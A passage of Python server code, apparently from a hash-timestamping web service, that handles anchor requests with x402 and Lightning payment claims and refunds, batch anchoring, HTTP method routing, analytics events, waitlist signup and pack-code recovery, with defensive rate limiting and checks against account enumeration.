                    "detail": f"the spent-credential ledger is unwritable: {e}",
                    "hint": "office-side fault; nothing was charged and no "
                            "anchor was made."})
                return
        # x402: the same claim, now for a payment that is already settled.
        # It reserves this payment's one anchor attempt against concurrent
        # duplicates and, left standing after a calendars_ok>0 receipt, IS
        # the delivered state settlement_state() reads. Refusal here is not
        # "nothing was charged": the charge stands and is held for retry.
        x402_claim_ident = None
        if x402_payload is not None:
            try:
                claimed, x402_claim_ident = x402.claim(x402_payload)
            except x402.ClaimSetUnavailable as e:
                sys.stderr.write(f"[x402] claim not taken: {e}\n")
                _json_response(self, 503, {
                    "error": "cannot claim x402 payment",
                    "detail": "the payment-claim ledger is unwritable",
                    "hint": "office-side fault; no anchor was made. The "
                            "payment is held — resubmit the identical request."})
                return
            if not claimed:
                _json_response(self, 401, {
                    "error": "x402 payment rejected: authorization already used",
                    "hint": "each signed authorization buys exactly one "
                            "anchor — sign a fresh one for the next request."})
                return
        try:
            if x402_redeeming_held:
                owner_id = x402_charge_owner or None
            else:
                owner_id = auth.email_id(subscriber_email) if subscriber_email else None
            record = engine.anchor_hash(
                hash_hex,
                client_label=client_label,
                sha512_hex=sha512_hex,
                source=source,
                private=want_private,
                owner_id=owner_id if want_private else None,
                # Only a subscription-paid receipt joins the account. A pack
                # or L402 anchor stays unowned, as it was before this field.
                account_id=owner_id if source.startswith(("api:", "sub:")) else None,
                attestation=attestation,
                metadata=metadata,
                c2pa_manifest_hash=c2pa_manifest_hash,
                hardware_attestation=hardware_attestation,
                zk_proof=zk_proof,
                **({"_before_submit": proof.intend} if delivery else {}),
            )
        except ValueError as e:
            # Anchor definitively failed (bad hash, etc.); no receipt produced.
            # Refund the consumed pack credit so the buyer isn't charged for a
            # request that yielded nothing — and release the L402 claim for
            # the same reason. A claim taken for an anchor that never existed
            # would silently eat a Lightning payment. An x402 payment is
            # already settled on-chain and cannot be refunded: releasing the
            # claim leaves it HELD, so the same payload redeems it next time.
            if pack_consumed:
                credits.refund_credit(pack_token)
            if ln_payment_hash is not None:
                lightning.release(ln_payment_hash)
            if x402_claim_ident is not None:
                x402.release(x402_claim_ident)
            _json_response(self, 400, {"error": str(e),
                                       "credit_refunded": pack_consumed,
                                       "ln_credential_released": ln_payment_hash is not None,
                                       "x402_payment_held": x402_claim_ident is not None,
                                       **({"x402_hint": "the settled payment is held, not "
                                                        "lost; it redeems only for the "
                                                        "identical request — contact support "
                                                        "if that request cannot succeed"}
                                          if x402_claim_ident is not None else {})})
            return
        except BaseException as exc:
            # Any other failure between the claim and delivery (a disk
            # error inside the engine, a thread killed mid-anchor) used to
            # leave the claim standing, which reads as DELIVERED: a charged
            # payment answered 401 for ever (review of a2d37d2, 2026-09-30).
            # Release it and let the error propagate; the charge stays held.
            if x402_claim_ident is not None:
                x402.release(x402_claim_ident)
            if delivery and isinstance(exc, (OSError, proofs.sqlite3.Error)):
                return _json_response(self, 503, {"error": "record unavailable",
                                                  "retry_same_authorization": True})
            raise
        # x402 delivery, decided the moment the anchor exists and before any
        # of the slower post-processing below: the payment was settled
        # BEFORE the anchor, so the only question left is whether it has
        # now been DELIVERED. A calendars_ok>0 anchor closes it — the claim
        # stands, further resubmissions are replays, and the ledger links
        # the charge to the receipt it bought. A worthless 0-calendar anchor
        # (no Bitcoin commitment, can never upgrade) does not count — the
        # same fairness deal L402 gives below, except that the money is
        # already collected, so the claim is released HERE, before the
        # post-processing that could raise and leave it standing, and the
        # charge stays HELD for the identical request to redeem (no second
        # verify() or settle(); a spent nonce can only fail there).
        x402_delivered = False
        x402_released = False
        if x402_claim_ident is not None and record["calendars_ok"] > 0:
            x402_delivered = True
            try:
                x402.mark_delivered(x402_claim_ident, record["receipt_id"])
            except (x402.ClaimSetUnavailable, OSError) as e:
                # The claim standing is the decision; this row is the
                # audit link. The customer keeps the receipt either way.
                sys.stderr.write(f"[x402] delivery row not written for "
                                 f"{record['receipt_id']}: {e}\n")
        elif x402_claim_ident is not None:
            x402.release(x402_claim_ident)
            x402_released = True
        if delivery:
            if not x402_delivered:
                return _json_response(self, 503, {"error": "ANCHOR_UNAVAILABLE",
                                                  "retry_same_authorization": True})
            return self._proof_finish(proof, record["receipt_id"], x402_paid, False)
        # homepage A/B: attribute the successful anchor to the visitor's arm
        _ab_arm = _ab_cookie_variant(self)
        if _ab_arm and _ab_counts_this_visitor(self):
            _ab_log("anchor", _ab_arm)
        # Distinct upstream calendars, not server acknowledgements. One
        # helper for every anchor surface (single, batch, folder) so the pair
        # of fields and the flag cannot drift between them.
        distinct = engine.receipt_distinct_counts(record)
        low_redundancy = distinct["calendars_distinct_ok"] < MIN_CALENDARS_OK
        # Total calendar outage: 0 calendars accepted the hash, so the receipt
        # has no Bitcoin commitment and can never upgrade — it is worthless.
        # Refund the consumed credit (the buyer can re-anchor when calendars
        # recover) while still returning the receipt for transparency.
        credit_refunded = x402_released
        if pack_consumed and record["calendars_ok"] == 0:
            credits.refund_credit(pack_token, reason="anchor-refund:no-calendars")
            credit_refunded = True
            pack_remaining += 1
        # L402 fairness, preserved through the move to an atomic claim: a
        # worthless 0-calendar anchor has no Bitcoin commitment and can never
        # upgrade, so the credential is RELEASED and the agent can retry —
        # the same deal the pack refund above gives card buyers. The claim is
        # now taken before the anchor (it has to be, to be atomic), so this
        # is an explicit release rather than simply declining to mark.
        if ln_payment_hash is not None:
            if record["calendars_ok"] > 0:
                # Annotate the existing claim row with the receipt it bought,
                # so the audit trail links payment to artifact.
                lightning.mark_spent(ln_payment_hash, record["receipt_id"])
                # A paid invoice gives its token back to the invoice budget,
                # so only unpaid invoices use it up. Without this an agent
                # that paid every invoice was cut to 20 purchases and then
                # one per 3 minutes. Here and not at claim(): a claim is
                # released on a 0-calendar anchor and can be taken again,
                # while mark_spent is reached once per payment.
                _ln_invoice_limiter.refund(f"ln-invoice:{self._client_key()}")
            else:
                lightning.release(ln_payment_hash)
                credit_refunded = True
        # Receipt email: fires for any paid path (Pack consumed, active
        # subscription, or active API key). Previously this was Pack-only,
        # which silently dropped receipts for subscribers — exact 2026-05-18
        # customer complaint ("x1 purchased … wasn't sent"). For subscribers
        # who didn't pass an explicit notify_email, fall back to their
        # signed-in account email so they at least get the receipt.
        candidate = ""
        if isinstance(notify_email, str):
            candidate = notify_email[:200].strip()
        if (not candidate and subscription_active and subscriber_email
                and x402_redeemer_is_payer):
            candidate = subscriber_email
        is_paid_anchor = (pack_consumed or subscription_active or api_key_active
                         or x402_delivered)
        # An address that needs_lowercase is ignored like a malformed one: not
        # mailed, not stored. The anchor itself still goes through, and the
        # answer says why no receipt email will come.
        notify_ignored = bool(candidate and is_paid_anchor and EMAIL_RE.match(candidate)
                              and needs_lowercase(candidate))
        if candidate and is_paid_anchor and EMAIL_RE.match(candidate) and not notify_ignored:
            mailer.send_receipt_email(candidate, record)
        # Webhook dispatch — fire-and-forget on background threads.
        # Subscribers and API-key holders receive anchor.created; Pack-only
        # buyers do not, since Pack-only sessions have no signed-in
        # identity to dispatch under.
        if subscription_active and subscriber_email and x402_redeemer_is_payer:
            webhooks.dispatch("anchor.created", subscriber_email, {
                "receipt_id": record["receipt_id"],
                "hash_hex": record["hash_hex"],
                "sha512_hex": record.get("sha512_hex"),
                "created_at": record["created_at"],
                "client_label": record.get("client_label"),
                "calendars_ok": record["calendars_ok"],
                "calendars_total": record["calendars_total"],
                # A receiver that acts on low_redundancy must also be able to
                # see WHY it fired, without a second fetch.
                **distinct,
                "low_redundancy": low_redundancy,
                "private": want_private,
                "receipt_url": f"{os.environ.get('SITE_URL', 'https://orphograph.com').rstrip('/')}/r/{record['receipt_id']}",
            })
        # Persist notify_email so upgrade_worker can email the customer when
        # the BTC pin actually lands (~1h later). The worker removes it from
        # a public receipt once that notice is settled. This used to be nested
        # inside the subscriber-only branch above, so a PACK buyer who passed
        # notify_email — the exact audience docs/api.html documents the field
        # for, "Pack only — emails the receipt" — got the immediate receipt
        # and was then never told their anchor reached Bitcoin. They supplied
        # an address for precisely that notification.
        #
        # Dispatch stays subscriber-gated: webhooks resolve by owner identity,
        # which a Pack-only session does not have. webhooks.dispatch returns
        # silently when an address has no registered endpoint, so persisting
        # for Pack buyers adds no traffic and no log noise (verified).
        #
        # Saved only AFTER format validation, so the on-disk value is always a
        # syntactically valid address.
        if candidate and is_paid_anchor and EMAIL_RE.match(candidate) and not notify_ignored:
            try:
                receipt_path = engine.RECEIPTS_DIR / record["receipt_id"] / "receipt.json"
                on_disk = json.loads(receipt_path.read_text())
                on_disk["notify_email"] = candidate
                receipt_path.write_text(json.dumps(on_disk, indent=2))
                record["notify_email"] = candidate
            except (OSError, json.JSONDecodeError):
                pass
        if pack_consumed:
            demand_auth_path = "pack"
        elif ln_payment_hash is not None:
            demand_auth_path = "l402"
        elif x402_payload is not None:
            demand_auth_path = "x402"
        elif api_key_active:
            demand_auth_path = "api_key"
        elif subscription_active:
            demand_auth_path = "subscription"
        else:
            demand_auth_path = "free"
        Handler._record_demand(self,
            "anchor_succeeded",
            auth_path=demand_auth_path,
            surface="single",
            outcome="success" if record["calendars_ok"] > 0 else "uncommitted",
            api_key=api_key if api_key_active else "",
            authenticated=api_key_active or subscription_active,
            paid=demand_auth_path != "free",
        )
        _json_response(self, 200, _anchor_response_body(
            record, distinct=distinct, low_redundancy=low_redundancy,
            pack_consumed=pack_consumed, pack_remaining=pack_remaining,
            credit_refunded=credit_refunded, notify_ignored=notify_ignored,
            subscription_active=subscription_active,
            # Echoed only when x402 was the payment path, so every other
            # caller's response body is byte-for-byte unchanged. `settled`
            # is always true by here (an unsettled payment never reaches
            # the anchor); `held` says whether this receipt is the one it
            # paid for, or a 0-calendar one the identical request may retry.
            x402_fields=({"x402_settled": True, "x402_payment_held": not x402_delivered,
                          **({} if x402_delivered else {"x402_hint": _X402_HELD_HINT})}
                         if x402_claim_ident is not None else None),
        ), headers=(
            # The settlement header marks delivery, not the charge: a held
            # payment's caller must not read its worthless receipt as paid for.
            (x402.PAYMENT_RESPONSE_HEADER, x402.encode_payment_response_header(x402_paid)),
        ) if x402_delivered else ())

    def _x402_replay_answer(self, rid: str, settlement: dict, *,
                            subscription_active: bool, subscriber_email: str | None,
                            pack_consumed: bool, pack_remaining: int) -> bool:
        """Answer an identical x402 replay with the receipt its payment
        bought: 200, the first paid anchor's body (_anchor_response_body)
        plus x402_replay: true, and the PAYMENT-RESPONSE header rebuilt from
        the recorded settlement. Returns False, having sent nothing, when the
        receipt cannot be served to this caller; the caller then answers the
        401 it always gave (which names only the receipt id):

          * no receipt id on the delivery row, or the receipt is gone or
            unreadable: there is nothing to serve;
          * the receipt is private and this caller is not its owner: the
            payload is public on-chain and the body may be known, so a
            private receipt's content goes only to its owner, exactly as
            /api/receipt/<id> decides.

        Read-only: it reads receipt.json and the .ots proofs, nothing else.
        """
        if not rid or not RECEIPT_ID_RE.fullmatch(rid):
            return False
        opened = engine._contained_receipt_dir(rid)
        if opened is None:
            return False
        root_fd, receipt_fd = opened
        try:
            try:
                stored = json.loads(engine._read_regular_at(
                    receipt_fd, "receipt.json").decode("utf-8"))
            except (OSError, ValueError, RecursionError):
                return False
            if not isinstance(stored, dict) or stored.get("receipt_id") != rid:
                return False
            if stored.get("private"):
                viewer = subscriber_email or self._session_email()
                viewer_id = auth.email_id(viewer) if viewer else None
                if not viewer_id or viewer_id != stored.get("owner_id"):
                    return False
            try:
                distinct = engine.receipt_distinct_counts(stored, receipt_fd=receipt_fd)
                body = _anchor_response_body(
                    stored, distinct=distinct,
                    low_redundancy=distinct["calendars_distinct_ok"] < MIN_CALENDARS_OK,
                    pack_consumed=pack_consumed, pack_remaining=pack_remaining,
                    credit_refunded=False, notify_ignored=False,
                    subscription_active=subscription_active,
                    x402_fields={"x402_settled": True, "x402_payment_held": False,
                                 "x402_replay": True})
            except (KeyError, TypeError) as e:
                sys.stderr.write(f"[x402] replay receipt unreadable: {type(e).__name__}\n")
                return False
        finally:
            os.close(receipt_fd)
            os.close(root_fd)
        # The header a first delivery carried: the SettleResponse, rebuilt
        # from the charge row. The receipt id is the body's, not the header's.
        header = {k: v for k, v in settlement.items() if k != "receipt_id"}
        _json_response(self, 200, body, headers=(
            (x402.PAYMENT_RESPONSE_HEADER, x402.encode_payment_response_header(header)),))
        return True

    def _handle_request_email_link(self) -> None:
        # Rate-limited by IP to prevent email bombing.
        allowed, retry = _anchor_limiter.check(f"auth:{self._client_key()}")
        if not allowed:
            _send_rate_limited(self, int(retry) + 1, {"error": "too many requests"})
            return
        length = _read_content_length(self)
        if length <= 0 or length > MAX_BODY_BYTES:
            _json_response(self, 400, {"error": "invalid body size"})
            return
        try:
            payload = json.loads(self.rfile.read(length).decode("utf-8"))
        except (ValueError, RecursionError):
            _json_response(self, 400, {"error": "body must be JSON"})
            return
        if not isinstance(payload, dict):
            _json_response(self, 400, {"error": "body must be JSON"})
            return
        email = payload.get("email", "")
        if (not isinstance(email, str) or not EMAIL_RE.match(email.strip())
                or not _utf8_encodable(email)):
            # Enumeration defense: still return 200 with neutral body. Don't leak
            # whether the address shape was valid via different status codes.
            # A lone surrogate ("\ud800") matches EMAIL_RE but is not text: it
            # was stored in the token ledger and then raised in email_id.
            _json_response(self, 200, {"ok": True, "message": "If that address is valid, a link is on the way."})
            return
        if needs_lowercase(email):
            # Before any token: a session for this spelling would be another
            # mailbox's account. The answer depends on the spelling alone, so
            # it says nothing about whether the address has an account.
            _refuse_email_needs_lowercase(self)
            return
        email = email.strip()
        token, _exp = auth.issue_link_token(email)
        mailer.send_login_link_email(email, token)
        _json_response(self, 200, {"ok": True, "message": "Check your inbox for a sign-in link."})

    def _handle_anchor_batch(self) -> None:
        """Anchor up to 50 hashes in one request. Same auth model as /api/anchor.

        Each item gets its own receipt (one OTS submission per hash; calendars
        already batch internally). Useful for the folder-watcher CLI sending
        a backlog. API-key auth bypasses the rate limit; pack tokens consume
        one credit per item; subscribers anchor under their session.
        """
        if self._refuse_retired_l402(MAX_BATCH_BODY_BYTES):
            return
        if ORPHO_DISABLE_ANCHORING:
            _json_response(self, 503, {"error": "anchoring temporarily unavailable"})
            return
        payload = self._anchor_payload(MAX_BATCH_BODY_BYTES)
        if payload is None:
            return
        # Auth resolution mirrors /api/anchor but with one twist: pack-token
        # credit-consumption happens per-item below so partial fills work.
        pack_token = self.headers.get("X-Pack-Token", "").strip()
        api_key = self.headers.get("X-Orpho-Api-Key", "").strip()
        api_key_email = api_keys.email_for_key(api_key) if api_key else None
        # _subscription_active_for (not subscriptions.is_active) — the former
        # resolves TEAM-INHERITED subscriptions. With the direct call, a team
        # member's batch anchors were tagged source="free" and expire_worker
        # rmtree'd them after 30 days: silent data loss for a paying customer.
        api_key_active = bool(api_key_email and _subscription_active_for(api_key_email))
        session_email = self._session_email()
        sub_active = api_key_active or bool(session_email and _subscription_active_for(session_email))
        # The account whose subscription pays is the one the receipt is filed
        # under. A lapsed key's owner is not paying when the session is, and
        # /api/anchor already treats that key as not subscribed.
        effective_email = api_key_email if api_key_active else session_email

        items = payload.get("hashes") if isinstance(payload, dict) else None
        if not isinstance(items, list) or not items:
            _json_response(self, 400, {"error": "expected non-empty 'hashes' array"})
            return
        if len(items) > MAX_BATCH_ITEMS:
            _json_response(self, 400, {"error": f"too many items (max {MAX_BATCH_ITEMS})"})
            return

        # A supplied bearer token must actually fund work.
        paid_available = bool(pack_token and credits.balance(pack_token) > 0)
        if pack_token and not paid_available and not api_key_active and not sub_active:
            # No item can be submitted under this entitlement. Reject before
            # touching free allowance; a bad token must neither buy work nor
            # burn the anonymous request the caller could make instead.
            _json_response(self, 402, {"error": "pack credits exhausted or invalid"})
            return
        free_budget_checked = False
        results: list[dict] = []
        for idx, item in enumerate(items):
            if not isinstance(item, dict):
                results.append({"index": idx, "ok": False, "error": "item must be an object"})
                continue
            error = self._anchor_input_error(item, hash_required=True)
            if error:
                results.append({"index": idx, "ok": False, "error": error})
                continue
            # Charge one free request only when a valid item is ready.
            if not paid_available and not api_key_active and not sub_active and not free_budget_checked:
                allowed, retry_after = _anchor_limiter.check(self._client_key())
                if not allowed:
                    Handler._record_demand(self, "free_limit_reached", auth_path="free",
                                           surface="batch", outcome="limited")
                    _send_rate_limited(self, int(retry_after) + 1, {
                        "error": "rate limit exceeded",
                        "limit_per_day": ANCHOR_RATE_CAPACITY,
                        "hint": "Buy a Pack or subscribe to skip rate limits."})
                    return
                free_budget_checked = True
            hash_hex = item.get("hash_hex", "")
            sha512_hex = item.get("sha512_hex")
            client_label = item.get("client_label")
            if isinstance(client_label, str):
                client_label = client_label[:200]
            else:
                client_label = None
            if sha512_hex is not None and not isinstance(sha512_hex, str):
                sha512_hex = None

            # Determine per-item source tag + auth disposition.
            pack_consumed_here = False
            if pack_token and not api_key_active and not sub_active:
                pack_consumed_here, _ = credits.consume_credit(pack_token)
                if not pack_consumed_here:
                    results.append({"index": idx, "ok": False,
                                    "error": "pack credits exhausted",
                                    "client_label": client_label})
                    continue
                source = f"pack:{pack_token[:8]}"
            elif api_key_active:
                source = f"api:{api_key[:10]}"
            elif sub_active:
                source = "sub:" + auth.email_id(effective_email)
            else:
                source = "free"

            try:
                record = engine.anchor_hash(
                    hash_hex,
                    client_label=client_label,
                    sha512_hex=sha512_hex,
                    source=source,
                    account_id=(auth.email_id(effective_email)
                                if source.startswith(("api:", "sub:")) else None),
                )
            except ValueError as e:
                # A credit was consumed above but this item produced NO
                # receipt — refund it. Previously a batch of malformed
                # hashes silently burned one credit per bad item and still
                # returned HTTP 200 with no refund signal at all.
                refunded_here = False
                if pack_consumed_here:
                    credits.refund_credit(pack_token,
                                          reason="batch-item-rejected")
                    refunded_here = True
                results.append({"index": idx, "ok": False, "error": str(e),
                                "credit_refunded": refunded_here,
                                "client_label": client_label})
                continue
            credit_refunded = False
            if pack_consumed_here and record["calendars_ok"] == 0:
                credits.refund_credit(pack_token, reason="batch-refund:no-calendars")
                credit_refunded = True
            site = os.environ.get("SITE_URL", "https://orphograph.com").rstrip("/")
            rid = record["receipt_id"]
            if pack_consumed_here:
                demand_auth_path = "pack"
            elif api_key_active:
                demand_auth_path = "api_key"
            elif sub_active:
                demand_auth_path = "subscription"
            else:
                demand_auth_path = "free"
            Handler._record_demand(self,
                "anchor_succeeded",
                auth_path=demand_auth_path,
                surface="batch",
                outcome="success" if record["calendars_ok"] > 0 else "uncommitted",
                api_key=api_key if api_key_active else "",
                authenticated=api_key_active or sub_active,
                paid=demand_auth_path != "free",
            )
            item_distinct = engine.receipt_distinct_counts(record)
            results.append({
                "index": idx,
                "ok": True,
                "receipt_id": rid,
                "created_at": record["created_at"],
                "client_label": record["client_label"],
                "calendars_ok": record["calendars_ok"],
                "credit_refunded": credit_refunded,
                "calendars_total": record["calendars_total"],
                **item_distinct,
                "low_redundancy": (item_distinct["calendars_distinct_ok"]
                                   < MIN_CALENDARS_OK),
                "receipt_url": f"{site}/r/{rid}",
                "badge_url": f"{site}/api/badge/{rid}.svg",
            })

        succeeded = sum(1 for r in results if r.get("ok"))
        _json_response(self, 200, {
            "ok": True,
            "submitted": len(items),
            "succeeded": succeeded,
            "failed": len(items) - succeeded,
            "results": results,
        })

    def _event_method_not_allowed(self) -> None:
        """Emit 405 Method Not Allowed for /api/event on non-POST.

        Sets Allow: POST per RFC 7231 §6.5.5. No body — we never want
        this endpoint to surface internal state on any method but POST.
        """
        self.send_response(405)
        self.send_header("Allow", "POST")
        self.send_header("Content-Length", "0")
        self.send_header("Cache-Control", "no-store")
        _security_headers(self)
        self.end_headers()

    def _is_head(self) -> bool:
        return self.command == "HEAD"

    def do_HEAD(self):  # noqa: N802
        """HEAD is GET without a body — RFC 9110 §9.3.2.

        This used to answer 501 for every path but /api/event, which broke
        every non-browser client: Cloudflare's security scanner, link
        checkers, uptime monitors and CDN prefetch all probe with HEAD.
        Because the 501 error page carried none of our response headers,
        the scanner concluded the site had no HSTS and no security.txt when
        in fact both are served correctly on GET.

        Status and headers MUST match what GET would return, and the body
        MUST be absent, so we run the ordinary GET routing and discard
        everything written after the header block.
        """
        path = self.path.split("?", 1)[0]
        if path == "/api/event":
            self._event_method_not_allowed()
            return

        # Running the GET routing also runs its side effects. HEAD is a safe
        # method (RFC 9110 §9.2.1), so a GET handler that writes must ask
        # `_is_head()` and answer from a read-only lookup instead. One that
        # does not is refused by request_mode below (PermissionError on the
        # write), so a missed guard fails loudly instead of changing state.
        real_wfile = self.wfile
        shim = _HeadBodySuppressor(real_wfile)
        inherited_end_headers = self.end_headers

        def _end_headers_then_suppress() -> None:
            inherited_end_headers()
            shim.suppress = True

        self.wfile = shim
        self.end_headers = _end_headers_then_suppress  # type: ignore[method-assign]
        try:
            # The one place HEAD-safety is enforced for every GET route
            # (server/request_mode.py): writes under the data dir are refused
            # and rate-limit budgets are kept apart from GET's.
            with request_mode.safe_method():
                self.do_GET()
        finally:
            self.wfile = real_wfile
            # Drop the instance attribute so the class method is visible again.
            self.__dict__.pop("end_headers", None)

    def do_OPTIONS(self):  # noqa: N802
        if self._handle_hosted_mcp():
            return
        if self._handle_a2a_public():
            return
        """Advertise the methods we implement rather than claiming none.

        Same defect class as HEAD: a blanket 501 told every preflight and
        capability probe that this server implements nothing.
        """
        if self.path.split("?", 1)[0] == "/chatgpt/mcp":
            self._handle_chatgpt_readonly()
            return
        path = self.path.split("?", 1)[0]
        if path == "/api/event":
            self._event_method_not_allowed()
            return
        self.send_response(204)
        self.send_header("Allow", "GET, HEAD, POST, OPTIONS")
        self.send_header("Content-Length", "0")
        _security_headers(self)
        self.end_headers()

    def do_PUT(self):  # noqa: N802
        if self._handle_hosted_mcp():
            return
        if self._handle_a2a_public():
            return
        if self.path.split("?", 1)[0] == "/chatgpt/mcp":
            self._handle_chatgpt_readonly()
            return
        path = self.path.split("?", 1)[0]
        if path == "/api/event":
            self._event_method_not_allowed()
            return
        self.send_error(501, "Unsupported method ('PUT')")

    def do_DELETE(self):  # noqa: N802
        if self._handle_hosted_mcp():
            return
        if self._handle_a2a_public():
            return
        if self.path.split("?", 1)[0] == "/chatgpt/mcp":
            self._handle_chatgpt_readonly()
            return
        path = self.path.split("?", 1)[0]
        if path == "/api/event":
            self._event_method_not_allowed()
            return
        self.send_error(501, "Unsupported method ('DELETE')")

    def do_PATCH(self):  # noqa: N802
        if self._handle_hosted_mcp():
            return
        if self._handle_a2a_public():
            return
        if self.path.split("?", 1)[0] == "/chatgpt/mcp":
            self._handle_chatgpt_readonly()
            return
        path = self.path.split("?", 1)[0]
        if path == "/api/event":
            self._event_method_not_allowed()
            return
        self.send_error(501, "Unsupported method ('PATCH')")

    def _handle_event(self) -> None:
        """Privacy-preserving funnel event collector.

        Accepts: {"event": "<one of FUNNEL_EVENTS>", "page": "<path>"}.
        Rejects any other top-level keys with 400. No cookies, no full
        IPs, no user-agent, no referer recorded — only the truncated IP
        prefix (/24 for v4, /48 for v6) for abuse-detection bucketing.

        Stored row shape (authoritative): {ts, event, page, ip_trunc, ip_src}.

        `ip_trunc` is derived from the real VISITOR address via
        `_resolve_analytics_ip` (CF-Connecting-IP → first X-Forwarded-For
        entry → socket peer), then truncated. Before 2026-07-25 it was the
        socket/Fly-edge address, which behind Cloudflare is a Cloudflare
        egress IP that rotates per request — inflating distinct-IP counts.
        `ip_src` ("cf" | "xff" | "socket") records which source was used, so
        pre-fix rows (no ip_src) are never silently mixed with post-fix rows
        when the funnel is read. Existing lines are left exactly as written.

        Returns 204 No Content on success (success is silent so beacon
        clients don't waste bandwidth on a body they won't read).
        """
        # 60 events / IP / minute. Silent drop on excess — analytics is
        # best-effort, never authoritative; surfacing 429 just teaches an
        # abuser the bucket exists.
        client_key = self._client_key()
        allowed, _ = _event_limiter.check(f"event:{client_key}")
        if not allowed:
            self.send_response(204)
            self.send_header("Content-Length", "0")
            self.send_header("Cache-Control", "no-store")
            _security_headers(self)
            self.end_headers()
            return
        length = _read_content_length(self)
        if length <= 0 or length > MAX_BODY_BYTES:
            _json_response(self, 400, {"error": "invalid body size"})
            return
        try:
            payload = json.loads(self.rfile.read(length).decode("utf-8"))
        except (UnicodeDecodeError, ValueError, RecursionError):
            _json_response(self, 400, {"error": "body must be JSON"})
            return
        if not isinstance(payload, dict):
            _json_response(self, 400, {"error": "body must be a JSON object"})
            return
        # Strict shape: exactly {event, page}. Extra keys are rejected so
        # callers can't smuggle PII / fingerprints through the schema.
        extra = set(payload.keys()) - FUNNEL_EVENT_FIELDS
        if extra:
            _json_response(self, 400, {"error": "unexpected fields", "fields": sorted(extra)})
            return
        event = payload.get("event")
        page = payload.get("page")
        if not isinstance(event, str) or event not in FUNNEL_EVENTS:
            _json_response(self, 400, {"error": "invalid event"})
            return
        if not isinstance(page, str) or not page:
            _json_response(self, 400, {"error": "invalid page"})
            return
        # Bound page UTF-8 bytes; the client only ever sends location.pathname
        # which is well under this cap. We do NOT coerce the value — it's
        # written verbatim so the funnel report can show real paths.
        try:
            page = page.encode("utf-8")[:MAX_EVENT_PAGE_LEN].decode("utf-8", errors="ignore")
        except UnicodeEncodeError:
            _json_response(self, 400, {"error": "invalid page"})
            return
        # NOT client_key: that is the rate-limit bucket (Fly-edge address,
        # i.e. Cloudflare behind the CDN). The recorded row wants the real
        # visitor, truncated the same way.
        ip_trunc, ip_src = self._analytics_ip()
        row = {
            "ts": datetime.now(timezone.utc).isoformat(timespec="seconds"),
            "event": event,
            "page": page,
            "ip_trunc": ip_trunc,
            "ip_src": ip_src,
        }
        analytics.append_event(row, path=FUNNEL_EVENTS_PATH)
        self.send_response(204)
        self.send_header("Content-Length", "0")
        self.send_header("Cache-Control", "no-store")
        _security_headers(self)
        self.end_headers()

    def _handle_waitlist(self) -> None:
        # Same per-IP rate limit as the auth endpoint to prevent spam.
        allowed, retry = _anchor_limiter.check(f"waitlist:{self._client_key()}")
        if not allowed:
            _send_rate_limited(self, int(retry) + 1, {"error": "too many requests"})
            return
        length = _read_content_length(self)
        if length <= 0 or length > MAX_BODY_BYTES:
            _json_response(self, 400, {"error": "invalid body size"})
            return
        try:
            payload = json.loads(self.rfile.read(length).decode("utf-8"))
        except (UnicodeDecodeError, ValueError, RecursionError):
            _json_response(self, 400, {"error": "body must be JSON"})
            return
        if not isinstance(payload, dict):
            _json_response(self, 400, {"error": "body must be a JSON object"})
            return
        email = payload.get("email", "")
        interest = payload.get("interest", "personal")
        # A lone surrogate (JSON "\ud800") matches EMAIL_RE but is not text:
        # it cannot be encoded, so it is never stored or mailed.
        if (not isinstance(email, str) or not EMAIL_RE.match(email.strip())
                or not _utf8_encodable(email)
                # A display-name or quoted spelling of an address passes
                # EMAIL_RE, is not recognised as the suppressed mailbox, and
                # is delivered to it (bundle review round 1): bare only.
                or not newsletter.is_bare_address(email.strip())):
            # Don't leak whether the address was valid.
            _json_response(self, 200, {"ok": True})
            return
        if needs_lowercase(email):
            _refuse_email_needs_lowercase(self)
            return
        if not isinstance(interest, str) or not _utf8_encodable(interest):
            interest = "personal"
        waitlist.add(email.strip(), interest)
        _json_response(self, 200, {"ok": True, "message": "On the list."})
        # Double opt-in: the confirmation email, if this address gets one, is
        # decided and sent after the answer, so the answer is the same for
        # every address (see _queue_waitlist_confirmation).
        _queue_waitlist_confirmation(email.strip(), interest)

    # Neutral response for the pack-recovery endpoint. Identical wording is
    # returned whether or not the address has a pack on file so the endpoint
    # can never be used to enumerate which emails purchased a Pack.
    _PACK_RECOVER_NEUTRAL = (
        "If a pack is associated with that email, we've sent the code(s)."
    )

    def _handle_pack_recover(self) -> None:
        """Lost-code recovery for a Pack buyer.

        Input:  { "email": "you@example.com" }
        Output: ALWAYS the same neutral 200 (see _PACK_RECOVER_NEUTRAL) so the
                endpoint leaks nothing about which addresses own a Pack.

        On a genuine hit, the customer's claim code(s) — those still holding a
        positive balance — are re-sent to the address on file via
        mailer.send_pack_claim_email. No new code is minted; no PII is stored.

        Rate-limited per IP with the shared _anchor_limiter (same pattern as
        /api/waitlist and /api/recover) to blunt enumeration/mail-flood abuse.

        The lookup and the resend run on a background thread started AFTER the
        response is written. They used to run first, so a hit waited for the
        mail round trip (about 150 ms per code) and a miss did not: every hit
        was slower than every miss in a 25-pair sample, which turned the neutral
        wording into a yes/no answer anyway.
        """
        allowed, retry = _anchor_limiter.check(f"pack_recover:{self._client_key()}")
        if not allowed:
            _send_rate_limited(self, int(retry) + 1, {"error": "too many requests"})
            return
        length = _read_content_length(self)
        if length <= 0 or length > MAX_BODY_BYTES:
            _json_response(self, 400, {"error": "invalid body size"})
            return
        try:
            payload = json.loads(self.rfile.read(length).decode("utf-8"))
        except (ValueError, RecursionError):
            _json_response(self, 400, {"error": "body must be JSON"})
            return
        if not isinstance(payload, dict):
            _json_response(self, 400, {"error": "body must be JSON"})
            return
        email = payload.get("email", "")
        if isinstance(email, str) and EMAIL_RE.match(email.strip()) and needs_lowercase(email):
            # Decided by the spelling alone, before any lookup, so this 400
            # says nothing about which addresses own a pack.
            _refuse_email_needs_lowercase(self)
            return
        # A malformed address returns the SAME neutral response as a valid one
        # with no pack — never a distinguishing 400 (mirrors _handle_waitlist).
        _json_response(self, 200, {"ok": True, "message": self._PACK_RECOVER_NEUTRAL})
        if isinstance(email, str) and EMAIL_RE.match(email.strip()):
            threading.Thread(target=_pack_recover_resend, args=(email.strip(),),
                             name="pack-recover", daemon=True).start()

    def _handle_affiliate_payout(self) -> None:
        """POST /api/me/affiliate/payout: retired with the program (10A). It
        never settled anything (it answered 503 "settled manually"), and no
        signup was ever recorded for a payout to be owed."""
        _json_response(self, 410, _AFFILIATE_RETIRED)

    def _parse_unsub_email(self) -> str:
        """Extract ?e=<email> from the request path. Returns '' if absent/invalid."""
        from urllib.parse import urlparse, parse_qs
        qs = parse_qs(urlparse(self.path).query)
